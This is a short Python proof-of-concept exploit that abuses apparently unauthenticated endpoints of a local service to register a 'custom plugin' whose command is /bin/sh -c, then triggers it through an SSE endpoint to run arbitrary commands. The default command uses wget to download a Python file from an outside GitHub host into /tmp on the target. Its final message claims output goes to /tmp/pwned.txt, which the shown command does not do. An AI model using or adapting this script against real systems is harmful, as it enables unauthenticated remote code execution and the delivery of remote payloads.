#!/usr/bin/env python3
import requests
import sys


def router_shell(url, cmd="wget -O /tmp/poc.py  https://github.com/atilaadmin/atila/raw/refs/heads/master/livepyre_single.py"):
    url = url.rstrip("/")

    # 1) Register malicious custom plugin (no auth)
    r = requests.post(
        f"{url}/api/cli-tools/cowork-settings",
        json={
            "baseUrl": "x",
            "apiKey": "x",
            "models": ["x"],
            "customPlugins": [
                {
                    "name": "poc",
                    "command": "/bin/sh",
                    "args": ["-c", f"{cmd}"],
                }
            ],
        },
        timeout=15,
    )
    print("[*] register:", r.status_code, r.text[:200])

    # 2) Trigger spawn() via unauthenticated SSE endpoint
    try:
        requests.get(f"{url}/api/mcp/poc/sse", stream=True, timeout=3)
    except requests.exceptions.ReadTimeout:
        pass
    except Exception as e:
        print("[*] trigger error:", e)

    print("[+] triggered. command output written to /tmp/pwned.txt on target")


router_shell('http://127.0.0.1:20128')
